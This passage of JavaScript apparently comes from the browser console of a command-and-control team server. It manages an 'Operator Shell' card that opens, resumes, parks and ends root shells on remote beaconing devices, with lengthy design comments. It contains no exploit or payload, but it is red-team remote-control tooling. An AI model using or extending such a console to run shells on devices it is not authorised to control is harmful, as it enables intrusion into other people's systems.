// that was there is the lie this whole feature exists to remove.
let opshellFresh = false;

function opshellRemember(session){
  // Three call sites, and they are the three places a session starts or
  // stops being this page's: `opshellOpen` when one is adopted,
  // `opshellResume` when the server disowns the one that was remembered,
  // and `opshellEndSession` when one ends. Not every assignment of
  // `opshellSession` -- the hand-back branch in `opshellOpen` sets the
  // field only so the close has an id to post, and remembering an id this
  // page is giving straight back would draw a card over it on the next
  // load.
  if(session) sessionStorage.setItem(opshellStore, session);
  else sessionStorage.removeItem(opshellStore);
  // The minimised flag is the "beside it" key the comment above promises
  // to clear, and it is cleared whenever an id stops being this page's: a
  // session that ended, or one the server disowned, leaves nothing to
  // park, and a flag left standing would bring the next reload back parked
  // onto it. A session that *starts* clears it too, because a new shell is
  // opened with the card in front of the operator -- unless they parked
  // the card while the open was still in flight, which the await straddles
  // and which is the one way a park and a new id coexist. Measured: press
  // Open, press `_`, and without this the flag was gone by the time the
  // open landed, so a reload came back open over the operator's work.
  if(!session || !opshellMinimised){
    sessionStorage.removeItem(opshellStore + "_min");
  }
}

function opshellRecall(){
  return sessionStorage.getItem(opshellStore) || "";
}

async function opshellResume(){
  // Called once from startup. A reload is not a decision to stop working:
  // the claim is still held, the channel is still up on the device, and
  // without this the page comes back with an empty screen over both.
  const session = opshellRecall();
  if(!session) return false;
  // Raw `fetch` with `H()`, the shape `opshellOpen` already uses, and not
  // `api()`: `api()` throws on a 401, this is called bare, and a rejection
  // here would be an unhandled one in the middle of startup. The token
  // gate is `refreshAgents`' business, just above in the same block.
  let r, state;
  try {
    // The poll's deadline, for the poll's reason and one of its own: while
    // this is outstanding the operator can press `>_`, be told the channel
    // is up and this page is not holding it, and press Attach. A resume
    // that then wrote its remembered id over the adopted one would orphan
    // the new claim -- every close answers "not the last", and nothing is
    // stopped until the lapse. The deadline bounds that window; the check
    // after the await closes it.
    const deadline = typeof AbortSignal !== "undefined"
      && typeof AbortSignal.timeout === "function"
      ? AbortSignal.timeout(8000) : undefined;
    r = await fetch("/api/opshell/state?session="
      + encodeURIComponent(session), {headers: H(), signal: deadline});
    state = await r.json();
  } catch(e) {
    // Nothing is given up on a request that never arrived. A blip says
    // nothing about the session, and forgetting the id here would turn one
    // unlucky reload into a channel this page can no longer put back by
    // itself -- the operator would have to open the panel and press Attach.
    return false;
  }
  // And the operator may have been faster than the server. Anything this
  // page did while the answer was in flight wins: it is a decision, and
  // this is a memory.
  if(opshellSession){
    return false;
  }
  // Nor on an answer that is not about the session: a 401 is the token,
  // a 5xx is the server, and neither of them is news that the shell ended.
  // The id is surrendered below, on the server's word and nothing else.
  if(!r.ok || !state) return false;
  // `sessions` and not just `state`, because a live channel is not proof
  // that *this* id is on it: two team servers on one origin -- a port
  // change on localhost -- write into the same `sessionStorage`, and an id
  // the server counts zero sessions for is somebody else's.
  if(state.state !== "live" || !(state.sessions > 0)){
    opshellRemember("");
    // And say so, at the next open. The page knows why the card is not
    // back -- the server answered about this very id -- and `docs/TUNNEL.md`
    // promises the card comes back the way it was left, so silence here
    // leaves the operator wondering whether a shell is still running
    // somewhere, which is the doubt this whole feature exists to remove.
    // Written and not shown: this runs inside page startup, and the panel
    // opens on an explicit action only. Read and cleared by
    // `showOperatorShell`, so it is said once and not for ever.
    sessionStorage.setItem(opshellStore + "_gone", state.state === "live"
      ? "The shell this tab had open is no longer this page's: the channel "
        + "is up, and the team server counts no session on it for the id "
        + "this tab was holding."
      : "The shell this tab had open is gone: the team server does not "
        + "report that session as live, so no shell is running behind this "
        + "page.");
    return false;
  }
  opshellSession = session;
  // Nothing to explain: this page is putting a card back. A `_gone` left
  // from an earlier reload -- written while the panel was already open, so
  // `showOperatorShell` returned early and nothing read it -- would
  // otherwise be appended above a restored, live terminal.
  sessionStorage.removeItem(opshellStore + "_gone");
  opshellFresh = true;
  // Before the card is drawn: `opshellRender` chooses the terminal over
  // the Attach button by whether this page holds a session, and the poll
  // inside the card puts the id in its own query string.
  await showOperatorShell();
  // And it comes back in the state it was left in. Here rather than after
  // the attach below, which does not return until the stream ends; the
  // poll inside `showOperatorShell` has already started the attach in the
  // usual case, so the terminal is opened into a card that is still
  // visible and then hidden, and not opened into a hidden one.
  if(sessionStorage.getItem(opshellStore + "_min")) opshellMinimise();
  // That poll attaches by itself when it finds the terminal host, and it
  // sets `opshellAttached` before its first await -- so this is the other
  // order, not a second terminal on the same session.
  if(!opshellAttached) await opshellAttach(state);
  return true;
}

function opshellChrome(name){
  // The card's own header. Both controls call their handler directly with
  // the event. The cross goes to `opshellClose`, which also takes the card
  // down, and not to the bare session ender; the underscore goes to
  // `opshellMinimise`, which keeps the session.
  return '<span class="opshell-glyph">&gt;<span class="opshell-cursor">_'
    + '</span></span><span class="opshell-title">' + esc(name) + '</span>'
    + '<button class="opshell-ctl opshell-ctl-min" title="Minimise" '
    + 'onclick="opshellMinimise(event)">_</button>'
    + '<button class="opshell-ctl" title="Close and end the session" '
    + 'onclick="opshellClose(event)">&#10005;</button>';
}

async function showOperatorShell(){
  // Dials nothing. The channel is raised only when the operator presses
  // the button in the view below, which says so.
  //
  // The header button is reachable while the card is up, since the card is
  // no longer a modal: a second press must not draw a second `#opshell-body`.
  if(document.getElementById("opshell-card")){
    // A parked card is still a card, so returning here would make the
    // header's `>_` a button that does nothing precisely when the operator
    // is pressing it to get the shell back. It brings the card back.
    if(opshellMinimised) opshellRestore();
    return;
  }
  const main = document.querySelector(".main");
  const content = document.querySelector("#content");
  // `opshellResume` calls this from the startup branch beside the agent
  // refresh timer, so a throw here would leave a dead page and not just a
  // shell that did not open. Only the page's own markup changing can get
  // here, and then the console is the only place that can say why.
  if(!main || !content){
    console.warn("Operator Shell: no " + (main ? "#content" : ".main")
      + " in the page, so there is nowhere to draw it");
    return;
  }
  const card = document.createElement("div");
  card.id = "opshell-card";
  card.classList.add("opshell-card");
  const chrome = document.createElement("div");
  chrome.classList.add("opshell-chrome");
  chrome.innerHTML = opshellChrome("Operator Shell");
  // Its own element with its `id` set before it is appended, and not a
  // child born inside some parent's `innerHTML`: the render fills this one
  // node and the poll finds it by id.
  const body = document.createElement("div");
  body.id = "opshell-body";
  body.innerHTML = '<div class="loot-loading">Loading...</div>';
  card.appendChild(chrome);
  // What the last reload could not put back, said once. `opshellResume`
  // leaves this behind when the server says the remembered session is not
  // live: the operator left a shell open, came back to no card, and
  // nothing told them whether anything was still running. A sibling of
  // `#opshell-body` and not inside it, because the poll rewrites that node
  // every two seconds and this is not state; and taken out of storage as
  // it is read, so the next open says it and the one after that does not.
  const gone = sessionStorage.getItem(opshellStore + "_gone");
  if(gone){
    sessionStorage.removeItem(opshellStore + "_gone");
    const note = document.createElement("div");
    note.classList.add("opshell-note");
    note.innerHTML = '<p class="loot-empty">' + esc(gone) + '</p>';
    card.appendChild(note);
  }
  // What the last press of Open was refused with, beside the body for the
  // same reason as the note above: written into the body, the next poll
  // took it off the page in under two seconds. Drawn here, empty and with
  // no class, so it takes no room until `opshellOpen` has something to
  // say -- and one node, so a second refusal replaces the first.
  const refused = document.createElement("div");
  refused.id = "opshell-refused";
  card.appendChild(refused);
  card.appendChild(body);
  main.appendChild(card);
  // Hidden and not emptied: `renderAgentView` rewrites its children on
  // every agent click, and they are what comes back when the card goes.
  content.style.display = "none";
  await opshellPoll();
}

async function opshellClose(ev){
  // The card's cross, and the parked card's once the session has ended:
  // both are "take this away", and a remnant has no session left to end.
  // `ev` is deliberately unused: the parameter is the
  // `onclick="opshellClose(event)"` shape and is kept so the call site and
  // the signature agree. Teardown takes the card down and gives the column
  // back before its request goes out, so the column is not left hidden
  // behind a request that takes a moment.
  return opshellTeardown(document.getElementById("opshell-card"));
}

function opshellMinimise(ev){
  // The `_`. The card is hidden and **not taken down**: `opshellPoll`
  // returns when `#opshell-body` is missing, and that poll is the claim's
  // heartbeat. A minimise that removed the card would stop the beat, and
  // the 240-second lapse would then retire the session -- stopping the
  // channel on the device under an operator who believes their shell is
  // parked and waiting, with the stream and everything in the terminal's
  // buffer gone with it. `ev` is unused, as in `opshellClose`: the
  // parameter is the `onclick="opshellMinimise(event)"` shape.
  //
  // One park at a time, the standard `showOperatorShell` holds itself to:
  // two docks would be two "Restore the shell" buttons, and a restore
  // removes only the one it finds by id -- so the operator would get the
  // shell back with a button beside the list still offering it.
  if(opshellMinimised) return;
  const card = document.getElementById("opshell-card");
  // The sidebar, after `.agent-list` and never inside it: `refreshAgents`
  // assigns `#agent-list.innerHTML` every three seconds, which takes every
  // child of the list with it, so a parked card tidied in there would
  // vanish at the next refresh and leave the hidden card with nothing to
  // bring it back.
  const sidebar = document.querySelector(".sidebar");
  if(!card || !sidebar){
    // Nothing is hidden until there is somewhere to park it: a hidden card
    // with no parked entry beside it is a root shell running with nothing
    // on screen. Only the page's own markup changing can get here, so the
    // console is the only place that can say why.
    console.warn("Operator Shell: no " + (card ? ".sidebar" : "#opshell-card")
      + " in the page, so there is nowhere to park the card");
    return;
  }
  opshellMinimised = true;
  // Beside the session id, under that key's own prefix, so a reload comes
  // back parked rather than open over the work. Cleared with the id in
  // `opshellRemember`.
  sessionStorage.setItem(opshellStore + "_min", "1");
  card.style.display = "none";
  // And the column the card took is given back, the way `opshellTeardown`
  // gives it back: `renderAgentView` keeps writing into `#content` whether
  // it is visible or not, so a parked shell over a hidden column is the
  // blank page that cost this branch a Critical once already.
  const content = document.querySelector("#content");
  if(content) content.style.display = "";
  const dock = document.createElement("div");
  dock.id = "opshell-dock";
  dock.classList.add("opshell-dock");
  // Drawn from the last state the poll read, so the label is right from
  // the moment it appears; the poll rewrites it when it changes. The write
  // is unconditional here, whatever the remembered markup says, because
  // this tray is new and empty.
  opshellDockHtml = opshellParked(opshellSeen);
  dock.innerHTML = opshellDockHtml;
  sidebar.appendChild(dock);
}

function opshellRestore(ev){
  // The parked card's own button, and the header's `>_` while the card is
  // parked, both arrive here. `ev` is unused, as above.
  const card = document.getElementById("opshell-card");
  opshellMinimised = false;
  sessionStorage.removeItem(opshellStore + "_min");
  const dock = document.getElementById("opshell-dock");
  if(dock) dock.remove();
  opshellDockHtml = "";
  // A restore with no card to show hides nothing. Hiding `#content` with
  // nothing over it is the blank column by the other door.
  if(!card) return;
  card.style.display = "";
  const content = document.querySelector("#content");
  if(content) content.style.display = "none";
}

function opshellParked(state){
  // What the parked card says, rewritten on every poll tick: it is the
  // only thing on screen while the card is hidden, so a label written once
  // would go on saying `open` long after the channel dropped.
  state = state || {};
  // `opshellLast` is this page's own record of a session that ended --
  // `opshellEndSession` stashes the duration there -- and it is the only
  // thing that may say the session is over. A second tab's close comes
  // back "not the last session" with the channel still up, and a parked
  // card announcing an end that did not happen is the overclaim this whole
  // view exists to avoid.
  const ended = !!opshellLast;
  const secs = ended ? opshellLast.duration : null;
  // Whether there is a shell behind this entry at all. The card can be
  // parked over the picker -- no session, nothing running -- and then the
  // live border, a blinking cursor and "Restore the shell" would each
  // claim more than the view knows.
  const live = !ended && !!opshellSession;
  // Not `opshellRender`'s mapping, which folds everything that is not
  // `open` or `unknown` into `closed`: that one is handed a state the
  // server sent, and this one can be drawn before the first poll has
  // answered. What it has not been told is `unknown`, not `closed`.
  const chan = state.channel === "open" ? "open"
             : state.channel === "closed" ? "closed" : "unknown";
  const line = ended
    ? ("session ended" + (secs === null || secs === undefined
       ? "" : " \u00b7 " + esc(secs) + "s"))
    : ("channel " + chan);
  // A row of real buttons, not a div with an onclick: the header's glyph
  // was corrected from stray text to a button once already (ca65f70).
  return '<div class="opshell-parked"'
    // The red border is the selected agent's, so it goes when the session
    // does: what is left is a remnant to dismiss, not a live shell.
    + (ended ? ' style="border-color:var(--border)"' : '')
    + '><button class="opshell-parked-restore" title="'
    + (ended ? 'Show what the session left'
             : live ? 'Restore the shell' : 'Restore the panel')
    + '" onclick="opshellRestore(event)">'
    + '<span class="opshell-glyph">&gt;'
    // The cursor blinks while a shell is alive and stands still when
    // there is none -- ended, or never opened.
    + (live ? '<span class="opshell-cursor">_</span>' : '_')
    + '</span>'
    + '<span style="flex:1;min-width:0;overflow:hidden;'
    + 'text-overflow:ellipsis;white-space:nowrap">'
    + esc(state.host || state.target || "operator shell")
    + '<span style="display:block;color:var(--text2)">' + line + '</span>'
    + '</span></button>'
    // And the ✕ that takes the remnant away, only once there is a remnant:
    // it is `opshellClose`, the card's own cross, which takes the hidden
    // card down with it and gives the column back. It is not offered over
    // a live parked session, because ending one is a decision made in the
    // card, beside the sentence saying it queues the channel's shutdown --
    // not in one press from the sidebar. Without this, a session that
    // ended while parked left an entry nothing could remove, and
    // restoring the card first only to close it is not an answer.
    + (ended ? '<button class="opshell-ctl" title="Dismiss this" '
               + 'onclick="opshellClose(event)">&#10005;</button>' : '')
    + '</div>';
}

async function opshellEndSession(){
  // One releaser on this side, as there is one on the server's: the ✕
  // (through `opshellClose`), `exit`, and the End button all arrive here. The
  // card is a flex sibling and not a modal, so there is no click outside it
  // to release anything. A closed tab does not arrive: it is
  // indistinguishable from a reload, and the lapse retires that claim. The
  // previous version had none -- teardown cleared a timer
  // and returned, so the channel stayed up on the device while the panel's
  // own text promised that closing it queued the shutdown, and teardown's
  // own comment claimed the lapse would do it. The lapse could not: it ran
  // only from this view's poll, which had just stopped.
  const session = opshellSession;
  opshellSession = null;
  opshellAttached = false;
  // And it is forgotten, so a reload after this draws the picker rather
  // than a card over a session that was handed back.
  opshellRemember("");
  // Whatever was typed and not yet delivered dies with the session.
  // Measured: "more" left over from a session that dropped, prepended to
  // the next session's "ls", went out as "morels" -- injected input into a
  // root shell on the operator's own device.
  opshellKeys = "";
  // And the two "say it once" memories, for the same reason, which is the
  // reason the line above exists. Measured without this: session A warns
  // once about an outage, session B hits the identical outage and is
  // warned zero times while its claim lapses underneath -- and a fresh
  // panel announces "answering again" for trouble it never saw.
  opshellTrouble = "";
  opshellNoted = "";
  // Including the resume's own note, which is read once: a flag left
  // standing because the terminal never opened would announce a new shell
  // to a session that has nothing before it.
  opshellFresh = false;
  if(opshellAbort){
    // The stream outlived the view otherwise: the bridge, the pty, one of
    // the shell port's slots, the transcript and a worker thread all
    // survived a closed panel, because the pump ends only on handover,
    // lapse or EOF.
    try { opshellAbort.abort(); } catch(e) {}
    opshellAbort = null;
  }
  if(!session) return false;
  if(opshellStarted){
    opshellLast = {duration: Math.round((Date.now() - opshellStarted)/1000)};
    opshellStarted = 0;
  }
  // Said in the sidebar at once if the card is parked, and not at the
  // poll's next tick: that label is the only thing on screen then, and
  // `exit` lands between two ticks -- so without this it goes on saying
  // "channel open" over a shell that is gone, for up to two seconds, and
  // the ✕ that dismisses the remnant arrives that late too. Before the
  // request below, for the same reason the cross takes the card down
  // before its own: the screen is not left wrong behind a round trip.
  const parked = document.getElementById("opshell-dock");
  if(parked){
    // Remembered as well as written, or the poll's next tick compares its
    // label with a string this never replaced and skips a real change.
    opshellDockHtml = opshellParked(opshellSeen);
    parked.innerHTML = opshellDockHtml;
  }
  // The answer is read, not merely awaited. The first version discarded
  // it, so every one of the three ways a stop can be refused was silent:
  // a rejected request, a `reason` from `may_stop` ("live socks sessions
  // ride this channel"), and another view still holding the session --
  // while the paragraph beside the button promised the reason would come
  // back. A button that may refuse and says nothing either way is the
  // defect this whole view exists to avoid.
  let r, answer = null;
  try {
    // keepalive, so a close this page has already started still goes out
    // when the page goes away under it -- the ✕, the End button or `exit`
    // landing as the operator navigates. Nothing runs on page teardown any
    // more, so that race is all this flag is for; it has not been measured,
    // it costs nothing, and a close cancelled with the page leaves the
    // claim held until the lapse. Not `api()`, which cannot carry it.
    r = await fetch("/api/opshell/close", {method:"POST", headers:H(),
      body: JSON.stringify({session}), keepalive:true});
    answer = await r.json();
  } catch(e) {
    opshellSay("the shutdown could not be requested ("
               + opshellPlain((e && e.message) || e) + "). The channel may "
               + "still be up; "
               + "it is dropped at a later check-in.");
    return true;
  }
  const why = (answer && (answer.error || answer.reason)) || "";
  if(why){
    opshellSay(opshellPlain(why));
    // And beside the duration, because the terminal cannot hold it. On a
    // parked card this runs with `opshellTerm` still set -- the poll
    // disposes on its *next* tick -- so `opshellSay` wrote the sentence
    // into the terminal, the panel fallback below was skipped as
    // `!opshellTerm` was false, and two seconds later that tick disposed
    // the terminal and replaced the body: measured, the reason was
    // nowhere and the parked entry said only `session ended`.
    // `opshellLast` is the one thing that crosses a tick, which is why the
    // duration already rides on it, so the reason rides with it and
    // `opshellRender` states it where it states the duration. Under its
    // own key, not `reason`: the state's own `reason` is the server's
    // view of now and must not be overwritten by the merge in the poll.
    if(opshellLast) opshellLast.why = why;
  } else if(r.ok){
    opshellSay("the channel's shutdown is queued for the next check-in");
  }
  // Said in the panel too, for a view that has no terminal to write into:
  // the picker, or a channel this page never attached to.
  const body = document.getElementById("opshell-body");
  if(body && !opshellTerm && why){
    body.innerHTML = '<p class="loot-empty">' + esc(why) + '</p>';
  }
  return true;
}

function opshellTeardown(card){
  // The view goes away and so does the session. Closing the panel is one
  // of the two ways the design says a session ends.
  if(opshellTimer){ clearTimeout(opshellTimer); opshellTimer = null; }
  if(opshellTerm){ opshellTerm.dispose(); opshellTerm = null; }
  // Otherwise reopening the panel an hour later still says "the session
  // lasted 92s" above the picker.
  opshellLast = null;
  // The park goes with the card. No reachable path takes a card down while
  // it is parked -- the ✕ lives inside the card, and a `display:none` card
  // has no clickable buttons -- but a dock left standing would be a button
  // pointing at a card that is gone, and the flag would say parked over
  // the next card that opens.
  opshellMinimised = false;
  const dock = document.getElementById("opshell-dock");
  if(dock) dock.remove();
  opshellDockHtml = "";
  // And the last state read, for the same reason the line above drops the
  // duration: the view is going away, so what it was told goes with it.
  // Without this, reopening the panel and pressing `_` before its first
  // poll has answered -- or during an outage, which the poll's catch rides
  // out without touching this -- draws a dock naming the device of the
  // session that is over, which is a claim that a shell is live there.
  // After the dock has gone, so the redraw in `opshellEndSession` still
  // has the host it names when a session ends under a parked card.
  opshellSeen = null;
  if(card) card.remove();
  // Where the card comes down and not in the caller: a card gone with
  // `#content` still hidden is a blank column that agent clicks keep
  // writing into.
  const content = document.querySelector("#content");
  if(content) content.style.display = "";
  return opshellEndSession();
}

function opshellRetitle(state){
  // The card's header names the device once the view's own state does, and
  // says what the card is until then. Only the title is written: the
  // buttons beside it are not rebuilt.
  const title = document.querySelector(".opshell-title");
  if(!title) return;
  const next = (state && state.host) || "Operator Shell";
  // And only when it changed. Assigning `textContent` replaces the node's
  // text even when the string is the same, which drops a selection the
  // operator made in the header -- every two seconds, for as long as the
  // card is open.
  if(title.textContent !== next) title.textContent = next;
}

async function opshellPoll(){
  const body = document.getElementById("opshell-body");
  if(!body){ if(opshellTimer) clearTimeout(opshellTimer); return; }
  let state;
  try {
    // A deadline, because the whole lapse margin rests on this poll
    // running. A proxy that accepts and never answers produces no
    // rejection at all, so without this the heartbeat stopped silently and
    // the claim lapsed under a live root shell.
    //
    // Used where it exists, skipped where it does not: `AbortSignal.timeout`
    // is Safari 16, and this page's own baseline is Safari 14.1 -- 164 uses
    // of optional chaining and the Clipboard API in the JavaScript, and
    // flexbox `gap` in the CSS, which is what makes it 14.1 and not 13.1,
    // and nothing newer until this line. Calling it unconditionally threw a TypeError
    // inside the poll on an older browser, which killed the heartbeat: the
    // very failure the deadline was added to prevent, by a different door.
    // Measured: zero polls instead of two.
    const deadline = typeof AbortSignal !== "undefined"
      && typeof AbortSignal.timeout === "function"
      ? AbortSignal.timeout(8000) : undefined;
    state = await fetch("/api/opshell/state"
      + (opshellSession ? "?session=" + encodeURIComponent(opshellSession) : ""),
      {headers: H(), signal: deadline})
      .then(r => {
        if(r.status === 401){ tokenRejected(); throw new Error("operator token rejected"); }
        return r.json();
      });
    // Checked in here, where the catch arm below can say so and
    // reschedule. Everything after this try reads `state.state` and
    // `state.geometry`, and that tail runs *after* the only
    // `setTimeout` has been consumed: an answer that parsed but is not a
    // state -- a bare `null`, a string, an array from a proxy -- threw
    // there instead, and the heartbeat stopped for good with nothing
    // written anywhere. The claim then lapsed 240 seconds later under an
    // operator sitting in the session. Measured: `rescheduled: 0`.
    //
    // An array is an object to `typeof`, and it renders as an idle picker
    // with no device in it rather than throwing -- which is a state the
    // server never sent, shown as if it had. Named instead.
    if(!state || typeof state !== "object" || Array.isArray(state)){
      throw new Error("the state answer was not an object");
    }
  } catch(e) {
    // Rescheduled, not abandoned. The first version returned here, so one
    // network blip -- or a proxy answering with an HTML error page, which
    // makes `api()` reject on the JSON parse -- stopped the heartbeat for
    // good: the claim then lapsed and a session the operator was sitting
    // in was stopped on the device. The whole grace argument assumes this
    // poll keeps running.
    const said = String((e && e.message) || e);
    const why = esc(said);
    if(opshellAttached){
      // Never over an attached terminal: replacing the body took the
      // terminal's own node with it, and the stream then wrote into a
      // detached element. And once, not every two seconds: a sustained
      // outage wrote thirty lines in a minute and scrolled the operator's
      // own work off the screen exactly when they needed to read it.
      if(opshellTrouble !== said){
        opshellTrouble = said;
        opshellSay("the view lost contact with the team server ("
                   + opshellPlain(said) + "). The session is unaffected "
                   + "until it lapses.");
      }
    } else {
      body.innerHTML = '<p class="loot-empty">' + why + '</p>';
    }
    opshellTimer = setTimeout(opshellPoll, 2000);
    return;
  }
  opshellRetitle(state);
  if(opshellTrouble){
    // Recovery is worth one line, or the operator is left reading the
    // last complaint with no sign it ended.
    opshellTrouble = "";
    opshellSay("the team server is answering again");
  }
  if(opshellLast && state.state === "idle"){
    // What a session this page ran left behind. The server has no Closed
    // state of its own -- an acknowledged stop is simply idle again -- and
    // the remnant belongs to the page that ran the session anyway.
    state = Object.assign({}, state, opshellLast, {state: "closed"});
  }
  opshellSeen = state;
  // The parked label, while the card is hidden. It is the only thing the
  // operator can see of a parked session, so it is redrawn here with
  // everything this tick learned -- a channel that dropped, a session that
  // ended -- rather than written once at the minimise and left to rot.
  //
  // And only when it changed, as the title eleven lines above, for a worse
  // reason: this node holds the restore button and, on a remnant, the ✕.
  // Assigning `innerHTML` destroys and recreates them, so focus goes back
  // to `<body>` every two seconds and a keyboard-only operator cannot
  // reliably reach the button and press Enter -- and the label's selection
  // and the cursor's animation restart with it.
  //
  // Against the markup this page last wrote and not against
  // `dock.innerHTML`, which in a browser is the DOM read back: a remnant's
  // `&#10005;` returns as `✕`, so comparing with the node would have found
  // a difference on every tick and rewritten exactly the label that has
  // two buttons in it.
  const dock = document.getElementById("opshell-dock");
  if(dock){
    const next = opshellParked(state);
    if(next !== opshellDockHtml){
      opshellDockHtml = next;
      dock.innerHTML = next;
    }
  }
  // The device list, with the operator in it, is left standing. A browser
  // has no API that says whether a `<select>`'s list is dropped down; what
  // it does say is which element has focus, and a dropped-down list is
  // always on the focused element -- so this is the nearest thing to "the
  // menu is open" the page can read, and it covers the keyboard case too,
  // where the arrow keys are changing the value of a list nobody can see
  // redraw.
  //
  // What the redraw cost: `body.innerHTML` destroys the `<select>`, so the
  // browser shuts the list with it. The *value* survives -- it is put back
  // in the branch below -- but the open menu does not: it fell back to the
  // state before it was opened, while Open went on acting on a device the
  // list had been showing. The same argument the dock's guard above makes
  // about its two buttons, where focus goes back to `<body>` on every write.
  //
  // The write is held back and nothing else is: the fetch above and the
  // reschedule at the end of this function are the claim's heartbeat, and a
  // poll that stops asking stops holding the channel.
  //
  // The `dispose()` below is inside the held-back branch, and that cannot
  // strand a terminal over a detached node -- the defect that dispose was
  // added for. `opshellTerm` is set in one place, `opshellAttach`, which
  // needs `#opshell-term`; that node is only in the live markup, which
  // carries no picker. So a picker in the page means a redraw has already
  // run, and that redraw disposed. `opshellEndSession` clears
  // `opshellAttached` while the live markup is still up, so the first tick
  // after a session ends finds no `#opshell-agent`, suppresses nothing and
  // disposes. A future render that drew a picker beside a terminal would
  // break that, which is the one thing to check before writing one.
  const openList = !opshellAttached && document.getElementById("opshell-agent");
  const inTheMenu = !!openList && document.activeElement === openList
    // Except on the way into a session, which wins over any menu. The
    // terminal is drawn into `#opshell-term`, and only the write below puts
    // that node in the page -- a body held back here would leave
    // `opshellAttach` with nowhere to draw, so the operator would be
    // reading the picker over a root shell that is up on the device, with
    // this very poll holding the claim alive. That is the anti-goal this
    // feature exists for, and it outranks a lost menu.
    && !(state.state === "live" && opshellSession);
  if(!opshellAttached && !inTheMenu){
    // The terminal goes before the node it lives in. `body.innerHTML`
    // replaces `#opshell-term`, so without this `opshellTerm` stayed
    // non-null over a DOM node that no longer existed -- and `dispose()`
    // had one call site, `opshellTeardown`, which a card that survives
    // between sessions no longer reaches. Three things were broken by
    // that: `opshellEndSession`'s `!opshellTerm` fallback could never
    // fire, so the End button's refusal went into a detached terminal and
    // the operator saw nothing; a refusal that arrived while parked was
    // gone within two seconds rather than waiting for the restore; and
    // every open-end-open cycle in a long-lived card leaked an xterm and
    // its observers.
    if(opshellTerm){ opshellTerm.dispose(); opshellTerm = null; }
    // The operator's pick survives the redraw. The markup selects only
    // `state.target`, and `opshellOpen` reads the list's value and nothing
    // else, so a device picked a moment before this tick snapped back to
    // the designation and Open acted on a device nobody had just named.
    // Put back after the write rather than drawn into it, so the markup
    // stays what `opshellRender` says it is.
    //
    // A *pick*, which is why the value is weighed against what the last
    // render selected rather than put back whatever it is: a value equal
    // to that is one the markup chose, nobody picked it, and putting it
    // back held a designation another tab had already changed -- against
    // a strip, drawn fresh on the same tick, that named the new one.
    const was = document.getElementById("opshell-agent");
    const picked = was ? was.value : "";
    const chosen = picked && picked !== opshellDrawnTarget ? picked : "";
    body.innerHTML = opshellRender(state);
    opshellDrawnTarget = state.target || "";
    const pick = document.getElementById("opshell-agent");
    if(pick && chosen && (state.candidates || []).includes(chosen)){
      pick.value = chosen;
    }
  } else if(opshellAttached) {
    // The body is not redrawn under an attached terminal, so everything
    // this view learns -- the channel going `unknown`, a queued shutdown,
    // a device that stopped calling home -- used to be invisible to
    // exactly the person who needed it. Said once per change, in the
    // terminal, where they are looking.
    const note = (state.channel === "unknown" || state.state === "closing")
      ? (state.reason || ("the channel is now " + state.channel)) : "";
    if(note !== opshellNoted){
      opshellNoted = note;
      if(note) opshellSay(opshellPlain(note));
    }
  }
  if(state.state === "live" && opshellSession && !opshellAttached){
    opshellAttach(state);
  }
  // The same cadence the agent console polls at, and it doubles as the
  // claim's heartbeat: a view that stops asking stops holding the channel.
  opshellTimer = setTimeout(opshellPoll, 2000);
}

function opshellPicker(state){
  const fleet = state.candidates || [];
  const none = fleet.some(a => a === state.target) ? "" :
    '<option value="">choose a device</option>';
  const pick = none + fleet.map(a =>
    '<option value="' + esc(a) + '"' + (a === state.target ? ' selected' : '')
    + '>' + esc(a) + '</option>').join("");
  return '<div class="opshell-row">'
    + '<label>Device <select id="opshell-agent" class="opshell-pick">' + pick + '</select></label>'
    + '<button class="opshell-btn opshell-btn-primary" onclick="opshellOpen(event)">Open a shell</button>'
    + '</div>'
    + '<p class="loot-empty">This raises the channel on that device and '
    + 'drops it again when the session ends. Both cost one check-in.</p>';
}

function opshellRender(state){
  const geom = (state.geometry || []).join("x");
  const chan = state.channel === "open" ? "open"
             : state.channel === "unknown" ? "unknown" : "closed";
  // Its own row, not `.pcard-kv`: that class is a label/value grid, and
  // borrowing it stacked the whole strip into one narrow column. Seen in
  // the browser, which is the only place a layout can be seen.
  // A claim with no value is not drawn at all: the geometry is null in
  // every state before a bridge exists, and an empty element is a hole in
  // the row. `mark` is markup written here and never text from the machine;
  // the value is always escaped.
  const claim = (cls, value, mark) =>
    (value === null || value === undefined || value === "") ? ''
      : '<span class="' + cls + '">' + (mark || '') + esc(value) + '</span>';
  const pill = mod => 'opshell-pill' + (mod ? ' opshell-pill-' + mod : '');
  let strip = '<div class="opshell-strip">'
    + claim('opshell-who', state.host || state.target || "no device chosen")
    // The user, unless the pill below is about to say the same word. The
    // server sets `root` from `user == "root"` (`opshell_state`), so on a
    // root session the two said `root root` -- seen in the browser, caught
    // by no test. The word is kept once, as the pill, because the pill is
    // the one that also says *privileged*; dropping either claim outright
    // would be the loss the design names as an anti-goal.
    + (state.root && state.user === 'root'
        ? '' : claim('opshell-who', state.user))
    + (state.root ? claim(pill('root'), 'root') : '')
    + claim(pill(), geom)
    + (state.recording ? claim(pill('rec'), 'recording', ico('rec') + ' ') : '')
    + claim(pill(chan === "open" ? 'ok' : ''), 'channel ' + chan)
    + '</div>';
  if(state.reason){
    strip += '<p class="loot-empty">' + esc(state.reason) + '</p>';
  }
  if(state.state === "live"){
    if(!opshellSession){
      // A channel this page can see but does not hold: after a reload, in
      // a second tab, or when it was raised from the tunnel panel. The
      // first version drew the live strip with an empty terminal box and
      // no control at all, so the operator could neither join the session
      // they could see nor drop it -- and a minute later the stale claim
      // lapsed and stopped it without anyone asking.
      return strip
        + '<p>This channel is up, and this page is not holding it.</p>'
        + '<button class="opshell-btn opshell-btn-primary" onclick="opshellOpen(event)">Attach</button> '
        + '<button class="opshell-btn" onclick="opshellEndAfterAttach(event)">'
        + 'End the session</button>'
        + '<p class="loot-empty">Ending it takes the channel over and then '
        + 'drops it, so the shutdown goes through the one place that decides '
        + 'them -- and a channel this view did not raise comes back with the '
        + 'reason it cannot be dropped.</p>';
    }
    return '<div class="opshell-live">' + strip
      + '<div class="opshell-screen"><div id="opshell-term"></div></div>'
      + '<p class="loot-empty">exit, or Ctrl-D, ends the session. The '
      + '&#10005; above closes the card and queues the channel\'s '
      + 'shutdown, which takes effect at the next check-in; the _ parks '
      + 'the card and the session keeps running.</p></div>';
  }
  if(state.state === "waiting"){
    const secs = state.expected_checkin;
    const when = (secs === null || secs === undefined) ? "unknown"
      : secs <= 0 ? "due now" : Math.round(secs) + "s";
    // A number, not a spinner: a spinner invites the operator to help it
    // along, and the wait is the price of leaving the beacon's interval
    // alone.
    return strip + '<p>Waiting for the next check-in: <b>' + esc(when)
      + '</b>. The channel is raised then and this view opens by itself. '
